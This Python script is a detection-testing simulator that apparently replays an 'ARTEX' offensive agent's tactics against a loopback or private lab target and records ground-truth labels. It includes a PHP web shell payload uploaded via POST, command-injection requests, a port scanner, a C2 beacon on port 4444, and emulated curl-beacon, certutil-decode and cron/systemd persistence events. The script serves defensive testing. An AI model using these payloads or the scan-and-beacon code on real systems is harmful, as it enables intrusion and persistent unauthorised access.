"""Deterministic mock agentic offensive framework (ARTEX-style) for the isolated lab.

Replays documented ARTEX TTPs against the lab target and writes ground-truth labels.
It never contacts any host other than --target (enforced: --target must be a loopback or private lab IP literal).

Scenarios:
  S1_benign          normal browsing with a browser UA, slow
  S2_plain_scan      TCP connect scan of many ports, no HTTP UA (behavioural only)
  S3_artex_ua_scan   connect scan + HTTP requests with ARTEX User-Agent
  S4_spoofed_ua      same as S3 but with a normal browser User-Agent (key evasion test)
  S5_webshell_drop   upload of a PHP web shell via POST + emulated certutil decode command
  S6_full_chain      scan -> exploit -> web shell upload/access -> C2 callback on port 4444
  S7_low_and_slow    one port every 5 s (expected to evade velocity thresholds)
  S8_rate_limited    spoofed UA, one HTTP request every 4 s (expected to evade)
"""
from __future__ import annotations

import argparse
import ipaddress
import json
import socket
import time
import urllib.error
import urllib.request
from pathlib import Path

HERE = Path(__file__).resolve().parent

BROWSER_UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
ARTEX_UA = "artex-agent/0.9 (planner-worker; linux/amd64)"
ARTEX_ENRICH_UA = "artex-enrich/1.0"

SCENARIOS = ["S1_benign", "S2_plain_scan", "S3_artex_ua_scan", "S4_spoofed_ua", "S5_webshell_drop", "S6_full_chain", "S7_low_and_slow", "S8_rate_limited"]


def validate_target(target: str) -> str:
    """Enforce the lab rule: --target must be a loopback or private (RFC 1918) IP literal.

    Hostnames are rejected so the check cannot be bypassed by DNS resolution, and the
    mock agent can only ever contact the isolated lab subnet or loopback.
    """
    try:
        ip = ipaddress.ip_address(target)
    except ValueError:
        raise SystemExit(f"--target must be a loopback or private IP literal, got {target!r}")
    if not (ip.is_loopback or (ip.is_private and not ip.is_unspecified)):
        raise SystemExit(f"--target must be a loopback or private IP address, got {target!r}")
    return str(ip)


def http(url: str, ua: str, method: str = "GET", data: bytes | None = None, timeout: float = 5.0) -> int:
    req = urllib.request.Request(url, data=data, method=method, headers={"User-Agent": ua, "Accept": "*/*"})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            r.read()
            return r.status
    except urllib.error.HTTPError as e:
        return e.code
    except Exception:
        return 0


def connect_scan(host: str, ports: list[int], delay: float = 0.02, timeout: float = 0.15) -> int:
    opened = 0
    for p in ports:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(timeout)
        try:
            if s.connect_ex((host, p)) == 0:
                opened += 1
        finally:
            s.close()
        if delay:
            time.sleep(delay)
    return opened


def c2_beacon(host: str, port: int, payload: bytes = b"id;hostname;uname -a\n", timeout: float = 1.0) -> bool:
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(timeout)
    try:
        s.connect((host, port))
        s.sendall(payload)
        try:
            s.recv(64)
        except Exception:
            pass
        return True
    except Exception:
        return False
    finally:
        s.close()


def _ep_event(ts: float, kind: str, **kw) -> dict:
    """Emulated Sysmon-shaped endpoint event (JSON lines) for the Linux lab host."""
    base = {"ts": ts, "source": "sysmon", "kind": kind, "hostname": "kali-lab", "user": "www-data", "image": "", "cmdline": "", "parent": "", "target": "", "details": "", "dest_ip": "", "dest_port": 0, "proto": "tcp"}
    base.update(kw)
    return base


def write_endpoint(path: Path, events: list[dict]) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    with path.open("a", encoding="utf-8") as fh:
        for ev in events:
            fh.write(json.dumps(ev) + "\n")


def run(scenario: str, target: str, port: int, out_dir: Path, c2_port: int = 4444, endpoint_log: Path | None = None) -> dict:
    base = f"http://{target}:{port}"
    t0 = time.time()
    gt: dict = {"scenario": scenario, "target": target, "port": port, "start_ts": t0, "first_malicious_ts": None, "expected_rules": [], "forbidden_rules": [], "notes": "", "endpoint_telemetry": "emulated"}
    ep: list[dict] = []

    if scenario == "S1_benign":
        for i in range(12):
            http(base + "/", BROWSER_UA)
            time.sleep(0.4)
            http(base + "/search?q=annual+report", BROWSER_UA)
            time.sleep(0.6)
            http(base + "/uploads/logo.png", BROWSER_UA)
            time.sleep(0.8)
        gt["notes"] = "Benign browsing baseline; any finding is a false positive."
    elif scenario == "S2_plain_scan":
        gt["first_malicious_ts"] = time.time()
        connect_scan(target, list(range(1, 61)), delay=0.02)
        gt["expected_rules"] = ["SCAN_BURST"]
        gt["notes"] = "Plain TCP connect scan of 60 ports; no AOF User-Agent."
    elif scenario == "S3_artex_ua_scan":
        gt["first_malicious_ts"] = time.time()
        connect_scan(target, list(range(1, 61)), delay=0.02)
        for i in range(6):
            http(base + f"/search?q={i}", ARTEX_UA)
        for i in range(4):
            http(base + f"/?probe={i}", ARTEX_ENRICH_UA)
        gt["expected_rules"] = ["AOF_USER_AGENT", "SCAN_BURST"]
        gt["notes"] = "ARTEX User-Agents plus connect scan."
    elif scenario == "S4_spoofed_ua":
        gt["first_malicious_ts"] = time.time()
        connect_scan(target, list(range(1, 61)), delay=0.02)
        for i in range(12):
            http(base + f"/search?q=probe{i}", BROWSER_UA)
            time.sleep(0.05)
        gt["expected_rules"] = ["SCAN_BURST"]
        gt["notes"] = "Same behaviour as S3 but with a browser User-Agent; only the behavioural layer can see it."
    elif scenario == "S5_webshell_drop":
        gt["first_malicious_ts"] = time.time()
        shell = b"<?php system($_GET['cmd']); ?>"
        http(base + "/vuln/upload?name=shell.php", BROWSER_UA, method="POST", data=shell)
        time.sleep(0.2)
        http(base + "/vuln/upload?name=cmd.jsp", BROWSER_UA, method="POST", data=b"<%@ page import='java.io.*' %>")
        time.sleep(0.2)
        http(base + "/uploads/shell.php?cmd=id", BROWSER_UA)
        now = time.time()
        ep = [
            _ep_event(now, "process", image="/usr/bin/certutil", cmdline="certutil -decode /tmp/artex_payload.b64 /var/www/html/uploads/shell.php", parent="/usr/sbin/apache2"),
            _ep_event(now + 0.2, "process", image="/bin/sh", cmdline="sh -c id", parent="/usr/sbin/apache2"),
            _ep_event(now + 0.4, "filecreate", image="/usr/bin/cp", target="/etc/systemd/system/artex-agent.service"),
        ]
        gt["expected_rules"] = ["WEB_SHELL_DROP", "WEBSHELL_CHILD_PROCESS", "PERSISTENCE"]
        gt["notes"] = "Web shell uploaded through the simulated unrestricted upload endpoint plus emulated Sysmon certutil -decode and systemd unit."
    elif scenario == "S6_full_chain":
        gt["first_malicious_ts"] = time.time()
        # 1. recon
        connect_scan(target, list(range(1, 41)) + [8080, 4444], delay=0.02)
        # 2. exploit: error-heavy probing then a 200 on the command injection endpoint
        for i in range(12):
            http(base + f"/admin/db_backup_{i}.php", ARTEX_UA)
            time.sleep(0.03)
        http(base + "/vuln/exec?cmd=id", ARTEX_UA)
        http(base + "/vuln/exec?cmd=whoami", ARTEX_UA)
        # 3. web shell upload + access
        http(base + "/vuln/upload?name=artex_shell.php", ARTEX_UA, method="POST", data=b"<?php system($_GET['cmd']); ?>")
        http(base + "/uploads/artex_shell.php?cmd=id", ARTEX_UA)
        now = time.time()
        ep = [
            _ep_event(now, "process", image="/bin/bash", cmdline="bash -c curl http://127.0.0.1:4444/beacon", parent="/usr/sbin/apache2"),
            _ep_event(now + 0.1, "filecreate", image="/usr/bin/cp", target="/etc/cron.d/artex_persist"),
            _ep_event(now + 0.2, "netconnect", image="/usr/bin/curl", dest_ip="127.0.0.1", dest_port=4444, proto="tcp"),
        ]
        # 4. C2 callback to listener on 4444
        time.sleep(0.2)
        for _ in range(3):
            c2_beacon(target, c2_port)
            time.sleep(0.3)
        gt["expected_rules"] = ["AOF_USER_AGENT", "SCAN_BURST", "WEB_SHELL_DROP", "WEBSHELL_CHILD_PROCESS", "PERSISTENCE", "C2_OUTBOUND", "TOOL_CHAIN"]
        gt["notes"] = "Full ARTEX-style chain: scan, exploit, web shell, C2 callback."
    elif scenario == "S7_low_and_slow":
        gt["first_malicious_ts"] = time.time()
        connect_scan(target, list(range(1, 31)), delay=5.0, timeout=0.3)
        gt["expected_rules"] = []
        gt["forbidden_rules"] = ["SCAN_BURST", "TOOL_CHAIN"]
        gt["notes"] = "One port every 5 s: below velocity thresholds; expected miss (boundary)."
    elif scenario == "S8_rate_limited":
        gt["first_malicious_ts"] = time.time()
        for i in range(8):
            http(base + f"/search?q=slow{i}", BROWSER_UA)
            time.sleep(4.0)
        gt["expected_rules"] = []
        gt["forbidden_rules"] = ["SCAN_BURST", "TOOL_CHAIN", "AOF_USER_AGENT"]
        gt["notes"] = "Spoofed UA with one request every 4 s: expected miss (boundary)."
    else:
        raise SystemExit(f"unknown scenario {scenario}")

    if endpoint_log is not None and ep:
        write_endpoint(endpoint_log, ep)
    gt["end_ts"] = time.time()
    out_dir.mkdir(parents=True, exist_ok=True)
    (out_dir / "ground_truth.json").write_text(json.dumps(gt, indent=2), encoding="utf-8")
    return gt


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("--scenario", required=True, choices=SCENARIOS)
    ap.add_argument("--target", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=8080)
    ap.add_argument("--c2-port", type=int, default=4444)
    ap.add_argument("--out", default="ground_truth")
    ap.add_argument("--endpoint-log", default="")
    a = ap.parse_args()
    target = validate_target(a.target)
    gt = run(a.scenario, target, a.port, Path(a.out), a.c2_port, Path(a.endpoint_log) if a.endpoint_log else None)
    print(json.dumps({"scenario": gt["scenario"], "expected_rules": gt["expected_rules"], "duration_s": round(gt["end_ts"] - gt["start_ts"], 1)}))


if __name__ == "__main__":
    main()
